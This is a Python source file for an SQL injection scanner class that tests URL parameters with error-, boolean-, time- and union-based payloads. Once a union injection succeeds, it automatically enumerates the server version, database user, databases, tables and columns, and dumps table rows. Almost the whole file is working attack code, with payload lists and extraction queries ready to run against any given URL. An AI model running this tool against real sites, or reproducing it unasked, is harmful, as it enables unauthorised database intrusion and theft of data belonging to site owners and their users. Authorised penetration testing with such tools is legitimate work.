import requests
import re
import time
import logging
import json
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import hashlib

logger = logging.getLogger(__name__)

class SQLiScanner:
    """Professional SQL Injection Scanner - Commercial Grade"""
    
    def __init__(self):
        self.timeout = 20
        self.max_retries = 3
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
        })
        
        self.payloads = self._generate_payloads()
        self.error_patterns = self._get_error_patterns()
        
    def _generate_payloads(self):
        """Generate comprehensive payload list"""
        payloads = []
        
        # Boolean-based
        for val in ['55', '1']:
            payloads.extend([
                f"{val} AND 1=1",
                f"{val} AND 1=2",
                f"{val}' AND '1'='1",
                f"{val}' AND '1'='2",
                f"{val}\" AND \"1\"=\"1",
                f"{val} OR 1=1",
                f"{val} OR 1=2",
            ])
        
        # Union-based (will be generated dynamically)
        # Error-based
        payloads.extend(["'", "''", '"', '""', "1'", '1"'])
        
        # Time-based
        payloads.extend([
            "1' AND SLEEP(5)--",
            "1' AND BENCHMARK(5000000,MD5(1))--",
            "1'; WAITFOR DELAY '00:00:05'--",
        ])
        
        return payloads
    
    def _get_error_patterns(self):
        """Comprehensive SQL error patterns"""
        return [
            r"SQL syntax.*MySQL",
            r"Warning.*mysql_",
            r"MySQLSyntaxErrorException",
            r"valid MySQL result",
            r"check the manual that corresponds to your MySQL",
            r"MySQL Query fail",
            r"PostgreSQL.*ERROR",
            r"Warning.*pg_",
            r"valid PostgreSQL result",
            r"Npgsql\.",
            r"PG::SyntaxError",
            r"Driver.*SQL.*Server",
            r"OLE DB.*SQL Server",
            r"SQL Server.*Driver",
            r"Warning.*mssql_",
            r"Microsoft SQL Native Client error",
            r"ODBC SQL Server Driver",
            r"SQLServer JDBC Driver",
            r"com\.microsoft\.sqlserver",
            r"Oracle error",
            r"Oracle.*Driver",
            r"Warning.*oci_",
            r"Warning.*ora_",
            r"quoted string not properly terminated",
            r"Unclosed quotation mark",
            r"syntax error at or near",
        ]
    
    def test_url(self, url):
        """Main scanning function - Professional grade"""
        logger.info(f"=" * 70)
        logger.info(f"Starting Professional SQL Injection Scan")
        logger.info(f"Target: {url}")
        logger.info(f"=" * 70)
        
        results = {
            'vulnerable': False,
            'vulnerabilities': [],
            'server_info': {},
            'databases': [],
            'tables': [],
            'columns': [],
            'data': [],
            'test_count': 0,
            'duration': 0,
            'column_count': 0,
            'injection_type': None
        }
        
        start_time = time.time()
        
        try:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if not params:
                return {'error': 'No parameters found in URL', 'vulnerable': False}
            
            for param_name in params.keys():
                logger.info(f"\n[*] Testing parameter: {param_name}")
                
                # Phase 1: Error-based (fastest)
                logger.info("[1/5] Error-based injection test...")
                vuln = self._test_error_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                    results['injection_type'] = 'Error-based'
                
                # Phase 2: Boolean-based
                logger.info("[2/5] Boolean-based blind injection test...")
                vuln = self._test_boolean_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                    if not results['injection_type']:
                        results['injection_type'] = 'Boolean-based'
                
                # Phase 3: Time-based
                logger.info("[3/5] Time-based blind injection test...")
                vuln = self._test_time_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                    if not results['injection_type']:
                        results['injection_type'] = 'Time-based'
                
                # Phase 4: Union-based (most powerful)
                logger.info("[4/5] Union-based injection test...")
                vuln = self._test_union_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                    results['column_count'] = vuln.get('columns', 0)
                    results['injection_type'] = 'Union-based'
                    
                    # Phase 5: Data Extraction (if Union works)
                    logger.info("[5/5] Data extraction phase...")
                    logger.info("  [*] Extracting server information...")
                    server_info = self._extract_server_info(url, param_name, vuln.get('columns', 0))
                    if server_info:
                        results['server_info'] = server_info
                    
                    logger.info("  [*] Extracting databases...")
                    dbs = self._extract_databases(url, param_name, vuln.get('columns', 0))
                    if dbs:
                        results['databases'] = dbs
                        logger.info(f"  [+] Found {len(dbs)} databases")
                        
                        # Get tables from first database
                        if dbs:
                            logger.info(f"  [*] Extracting tables from '{dbs[0]}'...")
                            tables = self._extract_tables(url, param_name, vuln.get('columns', 0), dbs[0])
                            if tables:
                                results['tables'] = tables
                                logger.info(f"  [+] Found {len(tables)} tables")
                                
                                # Get columns from first table
                                if tables:
                                    logger.info(f"  [*] Extracting columns from '{tables[0]}'...")
                                    columns = self._extract_columns(url, param_name, vuln.get('columns', 0), dbs[0], tables[0])
                                    if columns:
                                        results['columns'] = columns
                                        logger.info(f"  [+] Found {len(columns)} columns")
                                        
                                        # Dump data
                                        logger.info(f"  [*] Dumping data from '{dbs[0]}.{tables[0]}'...")
                                        data = self._dump_data(url, param_name, vuln.get('columns', 0), dbs[0], tables[0], columns)
                                        if data:
                                            results['data'] = data
                                            logger.info(f"  [+] Extracted {len(data)} rows")
                
                results['test_count'] += len(self.payloads)
            
            results['duration'] = time.time() - start_time
            logger.info(f"\n[*] Scan completed in {results['duration']:.2f} seconds")
            return results
            
        except Exception as e:
            logger.error(f"Scan error: {e}", exc_info=True)
            return {'error': str(e), 'vulnerable': False, 'duration': time.time() - start_time}
    
    def _test_boolean_based(self, url, param_name):
        try:
            normal_response = self.session.get(url, timeout=self.timeout)
            normal_length = len(normal_response.content)
            
            # Test numeric injection
            true_payload = "55 AND 1=1"
            test_url = self._inject_payload(url, param_name, true_payload)
            true_response = self.session.get(test_url, timeout=self.timeout)
            
            false_payload = "55 AND 1=2"
            test_url = self._inject_payload(url, param_name, false_payload)
            false_response = self.session.get(test_url, timeout=self.timeout)
            
            if len(true_response.content) != len(false_response.content) and true_response.status_code == 200:
                return {
                    'type': 'Boolean-based Blind (Numeric)',
                    'parameter': param_name,
                    'payload': true_payload,
                    'confidence': 'High',
                    'details': f'True: {len(true_response.content)}B, False: {len(false_response.content)}B'
                }
            
            # Test string injection
            true_payload = "1' AND '1'='1"
            test_url = self._inject_payload(url, param_name, true_payload)
            true_response = self.session.get(test_url, timeout=self.timeout)
            
            false_payload = "1' AND '1'='2"
            test_url = self._inject_payload(url, param_name, false_payload)
            false_response = self.session.get(test_url, timeout=self.timeout)
            
            if len(true_response.content) != len(false_response.content) and true_response.status_code == 200:
                return {
                    'type': 'Boolean-based Blind (String)',
                    'parameter': param_name,
                    'payload': true_payload,
                    'confidence': 'High',
                    'details': f'True: {len(true_response.content)}B, False: {len(false_response.content)}B'
                }
        except:
            pass
        return None
    
    def _test_error_based(self, url, param_name):
        try:
            for payload in ["'", "1'", '"', '1"']:
                test_url = self._inject_payload(url, param_name, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                for pattern in self.error_patterns:
                    match = re.search(pattern, response.text, re.IGNORECASE)
                    if match:
                        return {
                            'type': 'Error-based',
                            'parameter': param_name,
                            'payload': payload,
                            'confidence': 'High',
                            'error': match.group(0)[:150]
                        }
        except:
            pass
        return None
    
    def _test_time_based(self, url, param_name):
        try:
            # Baseline
            start = time.time()
            self.session.get(url, timeout=self.timeout)
            normal_time = time.time() - start
            
            # SLEEP test
            sleep_payload = "1' AND SLEEP(5)--"
            test_url = self._inject_payload(url, param_name, sleep_payload)
            
            start = time.time()
            try:
                self.session.get(test_url, timeout=self.timeout)
            except requests.Timeout:
                pass
            sleep_time = time.time() - start
            
            if sleep_time >= 4.5:
                return {
                    'type': 'Time-based Blind',
                    'parameter': param_name,
                    'payload': sleep_payload,
                    'confidence': 'High',
                    'details': f'Normal: {normal_time:.2f}s, Sleep: {sleep_time:.2f}s'
                }
        except:
            pass
        return None
    
    def _test_union_based(self, url, param_name):
        try:
            # Try direct UNION (1-10 columns)
            for test_cols in range(1, 11):
                nulls = ','.join(['NULL'] * test_cols)
                
                for prefix in ["55", "55'", "1'", "-1", "-1'"]:
                    payload = f"{prefix} UNION SELECT {nulls}"
                    test_url = self._inject_payload(url, param_name, payload)
                    
                    try:
                        response = self.session.get(test_url, timeout=self.timeout)
                        
                        if response.status_code == 200 and len(response.content) > 10000:
                            logger.info(f"    [+] UNION SUCCESS with {test_cols} columns using prefix '{prefix}'")
                            return {
                                'type': 'Union-based',
                                'parameter': param_name,
                                'payload': payload,
                                'confidence': 'High',
                                'columns': test_cols,
                                'prefix': prefix
                            }
                    except:
                        continue
        except:
            pass
        return None
    
    def _extract_server_info(self, url, param_name, col_count):
        """Extract MySQL server information"""
        server_info = {}
        
        try:
            # Get prefix from vulnerability
            prefixes = ["55", "55'", "-1", "-1'"]
            
            for prefix in prefixes:
                # Database name
                payload_parts = ['NULL'] * col_count
                payload_parts[0] = 'database()'
                payload_str = ','.join(payload_parts)
                
                payload = f"{prefix} UNION SELECT {payload_str}"
                test_url = self._inject_payload(url, param_name, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                if response.status_code == 200:
                    # Remove HTML tags
                    text = re.sub(r'<[^>]+>', ' ', response.text)
                    # Find database name
                    db_match = re.search(r'\b([a-zA-Z][a-zA-Z0-9_]{2,30})\b', text)
                    if db_match:
                        potential_db = db_match.group(1)
                        if potential_db.lower() not in ['doctype', 'html', 'head', 'body', 'meta', 'title']:
                            server_info['current_database'] = potential_db
                
                # Version
                payload_parts[0] = 'version()'
                payload_str = ','.join(payload_parts)
                payload = f"{prefix} UNION SELECT {payload_str}"
                test_url = self._inject_payload(url, param_name, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                if response.status_code == 200:
                    text = re.sub(r'<[^>]+>', ' ', response.text)
                    version_match = re.search(r'(\d+\.\d+\.\d+)', text)
                    if version_match:
                        server_info['version'] = version_match.group(1)
                
                # User
                payload_parts[0] = 'user()'
                payload_str = ','.join(payload_parts)
                payload = f"{prefix} UNION SELECT {payload_str}"
                test_url = self._inject_payload(url, param_name, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                if response.status_code == 200:
                    text = re.sub(r'<[^>]+>', ' ', response.text)
                    user_match = re.search(r'([a-zA-Z0-9_]+@[a-zA-Z0-9_]+)', text)
                    if user_match:
                        server_info['user'] = user_match.group(1)
                
                if server_info:
                    break
            
            return server_info
        except Exception as e:
            logger.error(f"Server info extraction error: {e}")
            return {}
    
    def _extract_databases(self, url, param_name, col_count):
        databases = []
        try:
            prefixes = ["55", "55'", "-1", "-1'"]
            common = ['information_schema', 'mysql', 'performance_schema', 'sys', 'test', 'phpmyadmin']
            
            for prefix in prefixes:
                # Try multiple databases with LIMIT
                for offset in range(0, 10):
                    payload_parts = ['NULL'] * col_count
                    payload_parts[0] = 'schema_name'
                    payload_str = ','.join(payload_parts)
                    
                    payload = f"{prefix} UNION SELECT {payload_str} FROM information_schema.schemata LIMIT 1 OFFSET {offset}"
                    test_url = self._inject_payload(url, param_name, payload)
                    
                    try:
                        response = self.session.get(test_url, timeout=self.timeout)
                        
                        if response.status_code == 200 and len(response.content) > 1000:
                            # Remove HTML and find database name
                            clean = re.sub(r'<[^>]+>', ' ', response.text)
                            # Look for database pattern
                            db_match = re.search(r'\b([a-zA-Z][a-zA-Z0-9_]{2,64})\b', clean)
                            
                            if db_match:
                                db_name = db_match.group(1)
                                if db_name.lower() not in common and db_name not in databases:
                                    databases.append(db_name)
                                    logger.info(f"    [+] Found database: {db_name}")
                        else:
                            # No more databases
                            break
                    except:
                        break
                
                if databases:
                    break
            
            return databases[:5]
        except Exception as e:
            logger.error(f"Database extraction error: {e}")
            return []
    
    def _extract_tables(self, url, param_name, col_count, database):
        tables = []
        try:
            prefixes = ["55", "55'", "-1", "-1'"]
            db_encoded = database.replace("'", "\\'") 
            
            for prefix in prefixes:
                # Try multiple tables with LIMIT/OFFSET
                for offset in range(0, 15):
                    payload_parts = ['NULL'] * col_count
                    payload_parts[0] = 'table_name'
                    payload_str = ','.join(payload_parts)
                    
                    payload = f"{prefix} UNION SELECT {payload_str} FROM information_schema.tables WHERE table_schema='{db_encoded}' LIMIT 1 OFFSET {offset}"
                    test_url = self._inject_payload(url, param_name, payload)
                    
                    try:
                        response = self.session.get(test_url, timeout=self.timeout)
                        
                        if response.status_code == 200 and len(response.content) > 1000:
                            clean = re.sub(r'<[^>]+>', ' ', response.text)
                            table_match = re.search(r'\b([a-zA-Z][a-zA-Z0-9_]{1,64})\b', clean)
                            
                            if table_match:
                                table_name = table_match.group(1)
                                if len(table_name) > 2 and table_name not in tables:
                                    tables.append(table_name)
                                    logger.info(f"    [+] Found table: {table_name}")
                        else:
                            break
                    except:
                        break
                
                if tables:
                    break
            
            return tables[:10]
        except Exception as e:
            logger.error(f"Table extraction error: {e}")
            return []
    
    def _extract_columns(self, url, param_name, col_count, database, table):
        columns = []
        try:
            prefixes = ["55", "55'", "-1", "-1'"]
            db_encoded = database.replace("'", "\\'") 
            table_encoded = table.replace("'", "\\'") 
            
            for prefix in prefixes:
                # Try multiple columns with LIMIT/OFFSET
                for offset in range(0, 15):
                    payload_parts = ['NULL'] * col_count
                    payload_parts[0] = 'column_name'
                    payload_str = ','.join(payload_parts)
                    
                    payload = f"{prefix} UNION SELECT {payload_str} FROM information_schema.columns WHERE table_schema='{db_encoded}' AND table_name='{table_encoded}' LIMIT 1 OFFSET {offset}"
                    test_url = self._inject_payload(url, param_name, payload)
                    
                    try:
                        response = self.session.get(test_url, timeout=self.timeout)
                        
                        if response.status_code == 200 and len(response.content) > 1000:
                            clean = re.sub(r'<[^>]+>', ' ', response.text)
                            col_match = re.search(r'\b([a-zA-Z_][a-zA-Z0-9_]{0,64})\b', clean)
                            
                            if col_match:
                                col_name = col_match.group(1)
                                if len(col_name) >= 2 and col_name not in columns:
                                    columns.append(col_name)
                                    logger.info(f"    [+] Found column: {col_name}")
                        else:
                            break
                    except:
                        break
                
                if columns:
                    break
            
            return columns[:10]
        except Exception as e:
            logger.error(f"Column extraction error: {e}")
            return []
    
    def _dump_data(self, url, param_name, col_count, database, table, columns):
        data = []
        try:
            # Dump first 3 columns for performance
            cols_to_dump = columns[:min(3, len(columns))]
            
            if not cols_to_dump:
                return []
            
            prefixes = ["55", "55'", "-1", "-1'"]
            db_encoded = database.replace("'", "\\'") 
            table_encoded = table.replace("'", "\\'") 
            
            for prefix in prefixes:
                payload_parts = ['NULL'] * col_count
                # Use CONCAT_WS with unique separator for each row
                concat_cols = ','.join([f"IFNULL(CAST({col} AS CHAR),'NULL')" for col in cols_to_dump])
                payload_parts[0] = f"GROUP_CONCAT(CONCAT_WS('###',{concat_cols}) SEPARATOR '|||')"
                payload_str = ','.join(payload_parts)
                
                payload = f"{prefix} UNION SELECT {payload_str} FROM {db_encoded}.{table_encoded} LIMIT 10"
                test_url = self._inject_payload(url, param_name, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                if response.status_code == 200:
                    if '|||' in response.text:
                        # Split by row separator
                        rows = response.text.split('|||')
                        
                        for row_text in rows:
                            # Remove HTML tags
                            clean = re.sub(r'<[^>]+>', '', row_text)
                            
                            # Look for our column separator
                            if '###' in clean:
                                values = clean.split('###')
                                if len(values) >= len(cols_to_dump):
                                    row = {}
                                    for i, col_name in enumerate(cols_to_dump):
                                        if i < len(values):
                                            # Clean value
                                            val = values[i].strip()
                                            if val and val != 'NULL' and len(val) > 0:
                                                row[col_name] = val
                                    
                                    if row and len(row) >= 2:  # At least 2 columns with data
                                        data.append(row)
                                        if len(data) >= 10:
                                            break
                        
                        if data:
                            logger.info(f"    [+] Dumped {len(data)} rows from '{database}.{table}'")
                            break
            
            return data
        except Exception as e:
            logger.error(f"Data dump error: {e}")
            return []
    
    def _inject_payload(self, url, param_name, payload):
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if param_name in params:
            params[param_name] = [payload]
        
        new_query = urlencode(params, doseq=True)
        new_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))
        return new_url
